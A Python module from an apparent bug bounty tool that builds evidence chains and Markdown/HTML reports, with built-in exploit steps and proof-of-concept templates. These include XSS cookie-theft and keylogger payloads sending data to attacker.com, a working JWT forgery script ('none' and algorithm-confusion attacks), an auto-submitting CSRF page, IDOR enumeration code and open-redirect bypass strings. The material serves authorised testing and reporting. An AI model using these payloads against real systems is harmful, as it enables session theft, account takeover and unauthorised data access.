"""
Evidence Chain Builder.
Creates visual and textual evidence chains for convincing bug bounty reports.

A well-structured evidence chain dramatically increases:
- Report acceptance rate
- Bounty payout amounts
- Credibility with security teams

Components:
1. Taint Flow Visualization - Source → Transformations → Sink
2. Code Path Mapping - File:Line navigation
3. Exploitation Steps - Reproducible attack sequence
4. Impact Assessment - Business impact quantification
5. PoC Generation Integration - Working exploit code
"""

import logging
import json
import hashlib
from typing import List, Dict, Any, Optional, Set, Tuple
from dataclasses import dataclass, field
from datetime import datetime
from pathlib import Path
from enum import Enum

from jsanalyzer.core.finding import Finding, Severity, Location

logger = logging.getLogger(__name__)


class EvidenceType(Enum):
    """Types of evidence in the chain."""
    SOURCE = "source"           # Where tainted data originates
    TRANSFORM = "transform"     # How data is modified
    PROPAGATION = "propagation" # How data flows between functions
    SINK = "sink"               # Where vulnerability manifests
    VALIDATION = "validation"   # Missing/bypassed security check
    CONTEXT = "context"         # Supporting contextual evidence


@dataclass
class EvidenceNode:
    """Single piece of evidence in the chain."""
    evidence_type: EvidenceType
    title: str
    description: str
    code_snippet: str
    file_path: str
    line_number: int
    column: int = 0
    metadata: Dict[str, Any] = field(default_factory=dict)
    
    def to_dict(self) -> Dict[str, Any]:
        return {
            "type": self.evidence_type.value,
            "title": self.title,
            "description": self.description,
            "code": self.code_snippet,
            "location": {
                "file": self.file_path,
                "line": self.line_number,
                "column": self.column
            },
            "metadata": self.metadata
        }


@dataclass 
class ExploitStep:
    """Single step in exploitation sequence."""
    step_number: int
    action: str
    expected_result: str
    tool: Optional[str] = None
    payload: Optional[str] = None
    screenshot_hint: Optional[str] = None
    
    def to_dict(self) -> Dict[str, Any]:
        return {
            "step": self.step_number,
            "action": self.action,
            "expected": self.expected_result,
            "tool": self.tool,
            "payload": self.payload,
            "screenshot_hint": self.screenshot_hint
        }


@dataclass
class EvidenceChain:
    """Complete evidence chain for a finding."""
    finding: Finding
    nodes: List[EvidenceNode] = field(default_factory=list)
    exploit_steps: List[ExploitStep] = field(default_factory=list)
    impact_analysis: Dict[str, Any] = field(default_factory=dict)
    poc_code: Optional[str] = None
    created_at: datetime = field(default_factory=datetime.now)
    
    @property
    def chain_id(self) -> str:
        """Unique identifier for this evidence chain."""
        content = f"{self.finding.title}:{self.finding.source_url}:{len(self.nodes)}"
        return hashlib.md5(content.encode()).hexdigest()[:12]
    
    def to_dict(self) -> Dict[str, Any]:
        return {
            "chain_id": self.chain_id,
            "finding": {
                "title": self.finding.title,
                "severity": self.finding.severity.value,
                "vulnerability_type": self.finding.vulnerability_type.value,
                "description": self.finding.description
            },
            "evidence_nodes": [n.to_dict() for n in self.nodes],
            "exploit_steps": [s.to_dict() for s in self.exploit_steps],
            "impact_analysis": self.impact_analysis,
            "poc_code": self.poc_code,
            "created_at": self.created_at.isoformat()
        }


class EvidenceChainBuilder:
    """
    Builds comprehensive evidence chains for findings.
    
    Creates structured, convincing evidence that:
    1. Shows complete data flow (source → sink)
    2. Demonstrates exploitability
    3. Quantifies business impact
    4. Provides reproduction steps
    5. Includes working PoC code
    
    This dramatically improves bug bounty report quality.
    """
    
    def __init__(self):
        self.chains: Dict[str, EvidenceChain] = {}
    
    def build_chain(self, finding: Finding, source_code: str = "") -> EvidenceChain:
        """
        Build complete evidence chain for a finding.
        
        Args:
            finding: The vulnerability finding
            source_code: Full source code for context extraction
        
        Returns:
            Complete evidence chain with all components
        """
        chain = EvidenceChain(finding=finding)
        
        # Extract evidence from finding
        chain.nodes = self._extract_evidence_nodes(finding, source_code)
        
        # Generate exploitation steps
        chain.exploit_steps = self._generate_exploit_steps(finding)
        
        # Analyze impact
        chain.impact_analysis = self._analyze_impact(finding)
        
        # Generate PoC code
        chain.poc_code = self._generate_poc_code(finding)
        
        # Cache the chain
        self.chains[chain.chain_id] = chain
        
        return chain
    
    def _extract_evidence_nodes(self, finding: Finding, source_code: str) -> List[EvidenceNode]:
        """Extract evidence nodes from finding."""
        nodes: List[EvidenceNode] = []
        
        # Primary evidence from finding location
        if finding.location:
            nodes.append(EvidenceNode(
                evidence_type=EvidenceType.SINK,
                title=f"Vulnerability Location: {finding.title}",
                description=f"The vulnerability manifests at this location.",
                code_snippet=finding.location.code_snippet or "",
                file_path=finding.location.file_path or finding.source_url,
                line_number=finding.location.line_start or 0,
                metadata={"primary": True}
            ))
        
        # Extract taint flow if available
        if finding.metadata:
            taint_flow = finding.metadata.get('taint_flow', [])
            for i, flow in enumerate(taint_flow):
                evidence_type = EvidenceType.SOURCE if i == 0 else (
                    EvidenceType.SINK if i == len(taint_flow) - 1 else EvidenceType.PROPAGATION
                )
                nodes.append(EvidenceNode(
                    evidence_type=evidence_type,
                    title=f"Data Flow Step {i + 1}",
                    description=flow.get('description', ''),
                    code_snippet=flow.get('code', ''),
                    file_path=flow.get('file', finding.source_url),
                    line_number=flow.get('line', 0),
                    metadata={"flow_index": i}
                ))
            
            # Extract gate results as validation evidence
            gate_results = finding.metadata.get('gate_results', [])
            for gate in gate_results:
                if gate.get('passed'):
                    nodes.append(EvidenceNode(
                        evidence_type=EvidenceType.VALIDATION,
                        title=f"Validation: {gate.get('gate_name', 'Check')}",
                        description=gate.get('details', ''),
                        code_snippet=str(gate.get('evidence', '')),
                        file_path=finding.source_url,
                        line_number=0,
                        metadata={"gate": gate}
                    ))
        
        return nodes
    
    def _generate_exploit_steps(self, finding: Finding) -> List[ExploitStep]:
        """Generate exploitation steps based on vulnerability type."""
        steps: List[ExploitStep] = []
        vuln_type = finding.vulnerability_type.value.lower()
        severity = finding.severity
        
        # Common first step - Identify the vulnerability
        steps.append(ExploitStep(
            step_number=1,
            action="Identify the vulnerable endpoint/function",
            expected_result=f"Locate {finding.title} at {finding.source_url}",
            screenshot_hint="Browser DevTools showing the vulnerable code"
        ))
        
        # Type-specific exploitation steps
        if 'xss' in vuln_type or 'cross-site' in vuln_type:
            steps.extend(self._xss_exploit_steps(finding))
        elif 'idor' in vuln_type or 'insecure direct' in vuln_type:
            steps.extend(self._idor_exploit_steps(finding))
        elif 'auth' in vuln_type or 'jwt' in vuln_type:
            steps.extend(self._auth_exploit_steps(finding))
        elif 'race' in vuln_type or 'toctou' in vuln_type:
            steps.extend(self._race_exploit_steps(finding))
        elif 'graphql' in vuln_type:
            steps.extend(self._graphql_exploit_steps(finding))
        elif 'ssrf' in vuln_type or 'redirect' in vuln_type:
            steps.extend(self._redirect_exploit_steps(finding))
        elif 'secret' in vuln_type or 'credential' in vuln_type:
            steps.extend(self._secrets_exploit_steps(finding))
        elif 'csrf' in vuln_type:
            steps.extend(self._csrf_exploit_steps(finding))
        else:
            steps.extend(self._generic_exploit_steps(finding))
        
        # Common last step - Document impact
        steps.append(ExploitStep(
            step_number=len(steps) + 1,
            action="Document the security impact",
            expected_result="Clear demonstration of data access or privilege escalation",
            screenshot_hint="Evidence of successful exploitation"
        ))
        
        return steps
    
    def _xss_exploit_steps(self, finding: Finding) -> List[ExploitStep]:
        """XSS-specific exploitation steps."""
        return [
            ExploitStep(
                step_number=2,
                action="Inject XSS payload into the identified input",
                expected_result="Payload reflected/executed in browser",
                tool="Browser (Chrome/Firefox)",
                payload='<img src=x onerror=alert(document.domain)>'
            ),
            ExploitStep(
                step_number=3,
                action="Verify script execution",
                expected_result="Alert box displays with document.domain",
                screenshot_hint="Alert dialog showing the domain"
            ),
            ExploitStep(
                step_number=4,
                action="Escalate to cookie theft PoC",
                expected_result="Session token captured",
                payload='<script>new Image().src="https://attacker.com/steal?c="+document.cookie</script>'
            )
        ]
    
    def _idor_exploit_steps(self, finding: Finding) -> List[ExploitStep]:
        """IDOR-specific exploitation steps."""
        return [
            ExploitStep(
                step_number=2,
                action="Create two test accounts (Account A and Account B)",
                expected_result="Two authenticated sessions available",
                tool="Browser/Burp Suite"
            ),
            ExploitStep(
                step_number=3,
                action="Access resource with Account A, note the object ID",
                expected_result="Object ID captured (e.g., /api/users/123)",
                tool="Burp Suite Proxy"
            ),
            ExploitStep(
                step_number=4,
                action="Switch to Account B, request Account A's resource",
                expected_result="Unauthorized access to Account A's data",
                tool="Burp Suite Repeater",
                screenshot_hint="Response showing other user's data"
            ),
            ExploitStep(
                step_number=5,
                action="Enumerate additional IDs to find more data",
                expected_result="Access to multiple unauthorized records",
                tool="Burp Intruder / ffuf"
            )
        ]
    
    def _auth_exploit_steps(self, finding: Finding) -> List[ExploitStep]:
        """Authentication bypass exploitation steps."""
        return [
            ExploitStep(
                step_number=2,
                action="Capture a valid JWT/auth token",
                expected_result="Token structure identified",
                tool="Burp Suite / jwt.io"
            ),
            ExploitStep(
                step_number=3,
                action="Decode token and identify claims",
                expected_result="Payload structure visible (role, user, exp)",
                tool="jwt.io / base64"
            ),
            ExploitStep(
                step_number=4,
                action="Modify token claims (e.g., role: admin)",
                expected_result="Forged token created",
                tool="jwt_tool / Python script",
                payload='{"alg":"none","typ":"JWT"}.{"role":"admin"}'
            ),
            ExploitStep(
                step_number=5,
                action="Submit forged token to protected endpoint",
                expected_result="Admin access granted with forged token",
                tool="Burp Repeater"
            )
        ]
    
    def _race_exploit_steps(self, finding: Finding) -> List[ExploitStep]:
        """Race condition exploitation steps."""
        return [
            ExploitStep(
                step_number=2,
                action="Identify the race-prone operation",
                expected_result="Endpoint that checks-then-acts identified",
                tool="Burp Suite"
            ),
            ExploitStep(
                step_number=3,
                action="Configure Turbo Intruder for parallel requests",
                expected_result="Script configured for 20-50 concurrent requests",
                tool="Burp Turbo Intruder",
                payload="""def queueRequests(target, wordlists):
    engine = RequestEngine(endpoint=target.endpoint,
                          concurrentConnections=30,
                          requestsPerConnection=1,
                          pipeline=False)
    for i in range(30):
        engine.queue(target.req, gate='race1')
    engine.openGate('race1')"""
            ),
            ExploitStep(
                step_number=4,
                action="Execute race attack",
                expected_result="Multiple requests succeed when only one should",
                screenshot_hint="Multiple 200 responses where only one expected"
            ),
            ExploitStep(
                step_number=5,
                action="Verify impact (double spend, multiple redemptions)",
                expected_result="Resource consumed multiple times",
                tool="Application UI / Database check"
            )
        ]
    
    def _graphql_exploit_steps(self, finding: Finding) -> List[ExploitStep]:
        """GraphQL-specific exploitation steps."""
        return [
            ExploitStep(
                step_number=2,
                action="Test introspection query",
                expected_result="Full schema returned",
                tool="GraphQL Playground / Altair",
                payload='{ __schema { types { name fields { name } } } }'
            ),
            ExploitStep(
                step_number=3,
                action="Identify sensitive queries/mutations",
                expected_result="Admin queries, user management mutations found",
                tool="GraphQL Voyager"
            ),
            ExploitStep(
                step_number=4,
                action="Execute unauthorized query",
                expected_result="Access to sensitive data without proper auth",
                tool="Burp Suite"
            )
        ]
    
    def _redirect_exploit_steps(self, finding: Finding) -> List[ExploitStep]:
        """Open redirect exploitation steps."""
        return [
            ExploitStep(
                step_number=2,
                action="Identify redirect parameter",
                expected_result="Parameter accepting URL (redirect=, url=, next=)",
                tool="Burp Suite"
            ),
            ExploitStep(
                step_number=3,
                action="Test basic external redirect",
                expected_result="Redirect to external domain",
                payload='https://evil.com'
            ),
            ExploitStep(
                step_number=4,
                action="Test bypass techniques",
                expected_result="Bypass validation if present",
                payload='//evil.com, https://evil.com@target.com, https://target.com.evil.com'
            )
        ]
    
    def _secrets_exploit_steps(self, finding: Finding) -> List[ExploitStep]:
        """Hardcoded secrets exploitation steps."""
        return [
            ExploitStep(
                step_number=2,
                action="Extract the secret/credential from code",
                expected_result="API key, password, or token captured",
                tool="VS Code / grep"
            ),
            ExploitStep(
                step_number=3,
                action="Identify the service the credential belongs to",
                expected_result="AWS, Stripe, SendGrid, etc. identified",
                tool="truffleHog / gitLeaks"
            ),
            ExploitStep(
                step_number=4,
                action="Test credential validity",
                expected_result="Confirm credential is still active",
                tool="Service-specific CLI / API"
            )
        ]
    
    def _csrf_exploit_steps(self, finding: Finding) -> List[ExploitStep]:
        """CSRF exploitation steps."""
        return [
            ExploitStep(
                step_number=2,
                action="Capture state-changing request",
                expected_result="POST/PUT/DELETE request identified",
                tool="Burp Suite"
            ),
            ExploitStep(
                step_number=3,
                action="Generate CSRF PoC page",
                expected_result="HTML page with auto-submitting form",
                tool="Burp Suite Pro / manual",
                payload='<form action="target" method="POST"><input name="param" value="evil"></form><script>document.forms[0].submit()</script>'
            ),
            ExploitStep(
                step_number=4,
                action="Test PoC while logged in as victim",
                expected_result="Action executed without user consent",
                screenshot_hint="State change confirmed"
            )
        ]
    
    def _generic_exploit_steps(self, finding: Finding) -> List[ExploitStep]:
        """Generic exploitation steps."""
        return [
            ExploitStep(
                step_number=2,
                action="Analyze the vulnerable code pattern",
                expected_result="Understanding of how vulnerability can be triggered",
                tool="Code review"
            ),
            ExploitStep(
                step_number=3,
                action="Craft exploit payload",
                expected_result="Payload ready for testing",
                tool="Based on vulnerability type"
            ),
            ExploitStep(
                step_number=4,
                action="Execute exploit against target",
                expected_result="Vulnerability confirmed exploitable",
                tool="Burp Suite / Browser"
            )
        ]
    
    def _analyze_impact(self, finding: Finding) -> Dict[str, Any]:
        """Analyze business impact of the vulnerability."""
        severity = finding.severity
        vuln_type = finding.vulnerability_type.value
        
        impact = {
            "confidentiality": "None",
            "integrity": "None", 
            "availability": "None",
            "scope": "Changed" if severity in [Severity.CRITICAL, Severity.HIGH] else "Unchanged",
            "business_impact": [],
            "affected_data": [],
            "estimated_bounty_range": "$0"
        }
        
        # Assess CIA impact based on vulnerability type
        if 'xss' in vuln_type.lower():
            impact["confidentiality"] = "High"
            impact["integrity"] = "High"
            impact["business_impact"] = [
                "Session hijacking",
                "Credential theft",
                "Phishing attacks",
                "Malware distribution"
            ]
            impact["affected_data"] = ["Session tokens", "User credentials", "Personal data"]
            
        elif 'idor' in vuln_type.lower() or 'auth' in vuln_type.lower():
            impact["confidentiality"] = "High"
            impact["integrity"] = "High"
            impact["business_impact"] = [
                "Unauthorized data access",
                "Privacy violations",
                "Regulatory non-compliance (GDPR, CCPA)"
            ]
            impact["affected_data"] = ["User PII", "Business data", "Financial records"]
            
        elif 'secret' in vuln_type.lower():
            impact["confidentiality"] = "High"
            impact["integrity"] = "High"
            impact["availability"] = "High"
            impact["business_impact"] = [
                "API abuse",
                "Unauthorized service access",
                "Financial fraud",
                "Data breach"
            ]
            
        # Estimate bounty range
        bounty_ranges = {
            Severity.CRITICAL: "$5,000 - $50,000+",
            Severity.HIGH: "$1,000 - $10,000",
            Severity.MEDIUM: "$250 - $2,500",
            Severity.LOW: "$50 - $500",
            Severity.INFO: "No bounty (informational)"
        }
        impact["estimated_bounty_range"] = bounty_ranges.get(severity, "$0")
        
        return impact
    
    def _generate_poc_code(self, finding: Finding) -> str:
        """Generate PoC code for the vulnerability."""
        vuln_type = finding.vulnerability_type.value.lower()
        
        if 'xss' in vuln_type:
            return self._xss_poc(finding)
        elif 'csrf' in vuln_type:
            return self._csrf_poc(finding)
        elif 'idor' in vuln_type:
            return self._idor_poc(finding)
        elif 'jwt' in vuln_type or 'auth' in vuln_type:
            return self._jwt_poc(finding)
        else:
            return self._generic_poc(finding)
    
    def _xss_poc(self, finding: Finding) -> str:
        """Generate XSS PoC."""
        return '''<!-- XSS Proof of Concept -->
<html>
<head><title>XSS PoC</title></head>
<body>
<h1>XSS Vulnerability PoC</h1>
<p>This page demonstrates the XSS vulnerability.</p>

<h2>Payload 1: Alert Box</h2>
<code>&lt;img src=x onerror=alert(document.domain)&gt;</code>

<h2>Payload 2: Cookie Theft</h2>
<code>&lt;script&gt;new Image().src="https://attacker.com/steal?c="+document.cookie&lt;/script&gt;</code>

<h2>Payload 3: Keylogger</h2>
<code>&lt;script&gt;document.onkeypress=function(e){new Image().src="https://attacker.com/log?k="+e.key}&lt;/script&gt;</code>

<h2>Impact</h2>
<ul>
<li>Session hijacking via cookie theft</li>
<li>Credential harvesting via fake login forms</li>
<li>Malware distribution</li>
</ul>
</body>
</html>'''
    
    def _csrf_poc(self, finding: Finding) -> str:
        """Generate CSRF PoC."""
        return '''<!-- CSRF Proof of Concept -->
<html>
<head><title>CSRF PoC</title></head>
<body>
<h1>CSRF Vulnerability PoC</h1>
<p>This page auto-submits a malicious request when loaded.</p>

<form id="csrf_form" action="https://target.com/api/action" method="POST">
    <input type="hidden" name="param1" value="malicious_value">
    <input type="hidden" name="param2" value="attacker_data">
</form>

<script>
// Auto-submit on page load
document.getElementById('csrf_form').submit();
</script>

<noscript>
<p>JavaScript is required. Please enable JavaScript and reload.</p>
</noscript>
</body>
</html>'''
    
    def _idor_poc(self, finding: Finding) -> str:
        """Generate IDOR PoC."""
        return '''#!/usr/bin/env python3
"""IDOR Proof of Concept"""
import requests

# Configuration
BASE_URL = "https://target.com"
VICTIM_ENDPOINT = "/api/users/{user_id}"
ATTACKER_TOKEN = "your_auth_token_here"

# Test IDOR by accessing other users' data
def test_idor():
    headers = {"Authorization": f"Bearer {ATTACKER_TOKEN}"}
    
    # Enumerate user IDs
    for user_id in range(1, 100):
        url = BASE_URL + VICTIM_ENDPOINT.format(user_id=user_id)
        response = requests.get(url, headers=headers, timeout=10)
        
        if response.status_code == 200:
            print(f"[+] IDOR Confirmed! Access to user {user_id}")
            print(f"    Data: {response.json()}")

if __name__ == "__main__":
    test_idor()
'''
    
    def _jwt_poc(self, finding: Finding) -> str:
        """Generate JWT attack PoC."""
        return '''#!/usr/bin/env python3
"""JWT Attack Proof of Concept"""
import base64
import json
import hmac
import hashlib

# Original token (replace with captured token)
original_token = "eyJ0eXAiOiJKV1QiLCJhbGciOiJIUzI1NiJ9.eyJ1c2VyIjoiZ3Vlc3QiLCJyb2xlIjoidXNlciJ9.xxx"

def forge_none_algorithm():
    """Forge token using 'none' algorithm attack."""
    header = {"typ": "JWT", "alg": "none"}
    payload = {"user": "admin", "role": "admin"}
    
    header_b64 = base64.urlsafe_b64encode(
        json.dumps(header).encode()
    ).decode().rstrip('=')
    
    payload_b64 = base64.urlsafe_b64encode(
        json.dumps(payload).encode()
    ).decode().rstrip('=')
    
    # Token with empty signature
    forged = f"{header_b64}.{payload_b64}."
    print(f"[+] Forged token (none algorithm): {forged}")
    return forged

def algorithm_confusion(public_key_path):
    """RS256 to HS256 algorithm confusion attack."""
    with open(public_key_path, 'r') as f:
        public_key = f.read()
    
    header = {"typ": "JWT", "alg": "HS256"}
    payload = {"user": "admin", "role": "admin"}
    
    header_b64 = base64.urlsafe_b64encode(
        json.dumps(header).encode()
    ).decode().rstrip('=')
    
    payload_b64 = base64.urlsafe_b64encode(
        json.dumps(payload).encode()
    ).decode().rstrip('=')
    
    # Sign with public key as HMAC secret
    message = f"{header_b64}.{payload_b64}".encode()
    signature = base64.urlsafe_b64encode(
        hmac.new(public_key.encode(), message, hashlib.sha256).digest()
    ).decode().rstrip('=')
    
    forged = f"{header_b64}.{payload_b64}.{signature}"
    print(f"[+] Forged token (algorithm confusion): {forged}")
    return forged

if __name__ == "__main__":
    forge_none_algorithm()
    # algorithm_confusion("public_key.pem")  # Uncomment with actual key
'''
    
    def _generic_poc(self, finding: Finding) -> str:
        """Generate generic PoC template."""
        return f'''#!/usr/bin/env python3
"""
Proof of Concept: {finding.title}
Severity: {finding.severity.value}
Source: {finding.source_url}

Description:
{finding.description[:500]}

Steps to Reproduce:
1. Navigate to the vulnerable endpoint
2. Inject the payload (customize below)
3. Observe the vulnerability trigger

"""
import requests

# Configuration - CUSTOMIZE THESE
TARGET_URL = "https://target.com/vulnerable/endpoint"
PAYLOAD = "your_payload_here"

def exploit():
    """Execute the exploit."""
    response = requests.get(TARGET_URL, params={{"input": PAYLOAD}}, timeout=10)
    print(f"Status: {{response.status_code}}")
    print(f"Response: {{response.text[:500]}}")
    
if __name__ == "__main__":
    exploit()
'''
    
    def render_markdown(self, chain: EvidenceChain) -> str:
        """Render evidence chain as Markdown report."""
        finding = chain.finding
        
        md = f"""# Security Finding: {finding.title}

## Summary
| Attribute | Value |
|-----------|-------|
| **Severity** | {finding.severity.value.upper()} |
| **Type** | {finding.vulnerability_type.value} |
| **Location** | {finding.source_url} |
| **Chain ID** | {chain.chain_id} |

## Description
{finding.description}

## Evidence Chain

"""
        # Add evidence nodes
        for i, node in enumerate(chain.nodes, 1):
            md += f"""### Evidence {i}: {node.title}
**Type:** {node.evidence_type.value.title()}
**Location:** `{node.file_path}:{node.line_number}`

{node.description}

```javascript
{node.code_snippet}
```

"""
        
        # Add exploitation steps
        md += "## Exploitation Steps\n\n"
        for step in chain.exploit_steps:
            md += f"""### Step {step.step_number}: {step.action}
**Expected Result:** {step.expected_result}
"""
            if step.tool:
                md += f"**Tool:** {step.tool}\n"
            if step.payload:
                md += f"""**Payload:**
```
{step.payload}
```
"""
            if step.screenshot_hint:
                md += f"*Screenshot Suggestion:* {step.screenshot_hint}\n"
            md += "\n"
        
        # Add impact analysis
        impact = chain.impact_analysis
        md += f"""## Impact Analysis

| Impact Type | Level |
|-------------|-------|
| Confidentiality | {impact.get('confidentiality', 'Unknown')} |
| Integrity | {impact.get('integrity', 'Unknown')} |
| Availability | {impact.get('availability', 'Unknown')} |

### Business Impact
"""
        for bi in impact.get('business_impact', []):
            md += f"- {bi}\n"
        
        md += f"""
### Estimated Bounty Range
**{impact.get('estimated_bounty_range', 'Unknown')}**

## Proof of Concept

```python
{chain.poc_code or '# No PoC generated'}
```

---
*Generated by JSAnalyzer Ultimate Evidence Chain Builder*
"""
        return md
    
    def render_html(self, chain: EvidenceChain) -> str:
        """Render evidence chain as HTML report with visualizations."""
        finding = chain.finding
        
        # Generate flow diagram data
        flow_nodes = []
        for i, node in enumerate(chain.nodes):
            flow_nodes.append({
                "id": i,
                "label": node.title[:30],
                "type": node.evidence_type.value,
                "description": node.description[:100]
            })
        
        html = f"""<!DOCTYPE html>
<html lang="en">
<head>
    <meta charset="UTF-8">
    <title>Evidence Chain: {finding.title}</title>
    <style>
        body {{ font-family: -apple-system, BlinkMacSystemFont, 'Segoe UI', Roboto, sans-serif; margin: 20px; background: #f5f5f5; }}
        .container {{ max-width: 1200px; margin: 0 auto; }}
        .header {{ background: linear-gradient(135deg, #667eea 0%, #764ba2 100%); color: white; padding: 30px; border-radius: 10px; margin-bottom: 20px; }}
        .severity-critical {{ border-left: 5px solid #dc3545; }}
        .severity-high {{ border-left: 5px solid #fd7e14; }}
        .severity-medium {{ border-left: 5px solid #ffc107; }}
        .severity-low {{ border-left: 5px solid #28a745; }}
        .card {{ background: white; border-radius: 10px; padding: 20px; margin-bottom: 20px; box-shadow: 0 2px 10px rgba(0,0,0,0.1); }}
        .evidence-node {{ border-left: 4px solid #667eea; padding-left: 15px; margin: 15px 0; }}
        .step {{ display: flex; align-items: flex-start; margin: 15px 0; }}
        .step-number {{ background: #667eea; color: white; width: 30px; height: 30px; border-radius: 50%; display: flex; align-items: center; justify-content: center; margin-right: 15px; flex-shrink: 0; }}
        code {{ background: #f8f9fa; padding: 2px 6px; border-radius: 4px; font-family: 'Monaco', 'Consolas', monospace; }}
        pre {{ background: #2d2d2d; color: #f8f8f2; padding: 15px; border-radius: 8px; overflow-x: auto; }}
        .impact-grid {{ display: grid; grid-template-columns: repeat(3, 1fr); gap: 10px; }}
        .impact-item {{ text-align: center; padding: 15px; background: #f8f9fa; border-radius: 8px; }}
        .bounty-badge {{ display: inline-block; background: #28a745; color: white; padding: 8px 16px; border-radius: 20px; font-weight: bold; }}
        .flow-diagram {{ display: flex; align-items: center; justify-content: center; padding: 20px; background: #f8f9fa; border-radius: 8px; overflow-x: auto; }}
        .flow-node {{ padding: 10px 20px; background: #667eea; color: white; border-radius: 8px; margin: 0 5px; white-space: nowrap; }}
        .flow-arrow {{ font-size: 24px; color: #667eea; margin: 0 10px; }}
    </style>
</head>
<body>
<div class="container">
    <div class="header severity-{finding.severity.value}">
        <h1>{finding.title}</h1>
        <p><strong>Severity:</strong> {finding.severity.value.upper()} | <strong>Type:</strong> {finding.vulnerability_type.value} | <strong>Chain ID:</strong> {chain.chain_id}</p>
    </div>
    
    <div class="card">
        <h2>📝 Description</h2>
        <p>{finding.description.replace(chr(10), '<br>')}</p>
    </div>
    
    <div class="card">
        <h2>🔗 Evidence Flow</h2>
        <div class="flow-diagram">
"""
        
        # Add flow nodes
        for i, node in enumerate(chain.nodes):
            if i > 0:
                html += '<span class="flow-arrow">→</span>'
            html += f'<div class="flow-node">{node.evidence_type.value.title()}</div>'
        
        html += """
        </div>
    </div>
    
    <div class="card">
        <h2>🔍 Evidence Details</h2>
"""
        for i, node in enumerate(chain.nodes, 1):
            html += f"""
        <div class="evidence-node">
            <h3>Evidence {i}: {node.title}</h3>
            <p><strong>Type:</strong> {node.evidence_type.value.title()} | <strong>Location:</strong> <code>{node.file_path}:{node.line_number}</code></p>
            <p>{node.description}</p>
            <pre><code>{node.code_snippet}</code></pre>
        </div>
"""
        
        html += """
    </div>
    
    <div class="card">
        <h2>⚔️ Exploitation Steps</h2>
"""
        for step in chain.exploit_steps:
            html += f"""
        <div class="step">
            <div class="step-number">{step.step_number}</div>
            <div>
                <strong>{step.action}</strong><br>
                <span style="color: #666;">Expected: {step.expected_result}</span>
                {f'<br><code>{step.tool}</code>' if step.tool else ''}
            </div>
        </div>
"""
        
        impact = chain.impact_analysis
        html += f"""
    </div>
    
    <div class="card">
        <h2>💥 Impact Analysis</h2>
        <div class="impact-grid">
            <div class="impact-item">
                <strong>Confidentiality</strong><br>
                {impact.get('confidentiality', 'Unknown')}
            </div>
            <div class="impact-item">
                <strong>Integrity</strong><br>
                {impact.get('integrity', 'Unknown')}
            </div>
            <div class="impact-item">
                <strong>Availability</strong><br>
                {impact.get('availability', 'Unknown')}
            </div>
        </div>
        <h3>Business Impact</h3>
        <ul>
"""
        for bi in impact.get('business_impact', []):
            html += f"            <li>{bi}</li>\n"
        
        html += f"""
        </ul>
        <h3>Estimated Bounty</h3>
        <span class="bounty-badge">{impact.get('estimated_bounty_range', 'Unknown')}</span>
    </div>
    
    <div class="card">
        <h2>🔧 Proof of Concept</h2>
        <pre><code>{chain.poc_code or '# No PoC generated'}</code></pre>
    </div>
</div>
</body>
</html>"""
        
        return html
    
    def save_chain(self, chain: EvidenceChain, output_dir: Path, format: str = "all") -> Dict[str, Path]:
        """Save evidence chain to files."""
        output_dir = Path(output_dir)
        output_dir.mkdir(parents=True, exist_ok=True)
        
        saved_files = {}
        base_name = f"evidence_{chain.chain_id}"
        
        if format in ["all", "json"]:
            json_path = output_dir / f"{base_name}.json"
            with open(json_path, 'w') as f:
                json.dump(chain.to_dict(), f, indent=2, default=str)
            saved_files["json"] = json_path
        
        if format in ["all", "markdown", "md"]:
            md_path = output_dir / f"{base_name}.md"
            with open(md_path, 'w') as f:
                f.write(self.render_markdown(chain))
            saved_files["markdown"] = md_path
        
        if format in ["all", "html"]:
            html_path = output_dir / f"{base_name}.html"
            with open(html_path, 'w') as f:
                f.write(self.render_html(chain))
            saved_files["html"] = html_path
        
        logger.info(f"Saved evidence chain {chain.chain_id} to {output_dir}")
        return saved_files
